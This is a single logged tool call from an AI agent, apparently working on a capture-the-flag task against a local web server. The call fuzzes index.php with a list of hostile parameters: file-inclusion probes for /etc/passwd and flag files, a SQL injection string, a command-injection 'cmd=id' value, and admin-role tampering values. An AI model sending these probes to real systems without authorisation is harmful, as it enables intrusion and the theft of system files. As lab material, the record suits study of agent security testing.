# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":20,"url":"http://127.0.0.1:32889/index.php?{{params(kv)}}","variables":{"kv":["page=flag","page=flag.txt","page=/etc/passwd","file=flag.txt","file=/etc/passwd","include=flag.txt","view=flag.txt","lang=flag.txt","template=flag.txt","id=1","id=1' or '1'='1","user=admin","cmd=id","debug=1","show=1","source=1","admin=1","access=1","role=admin","level=admin"]}},"identifier":"index_param_fuzz"}
```

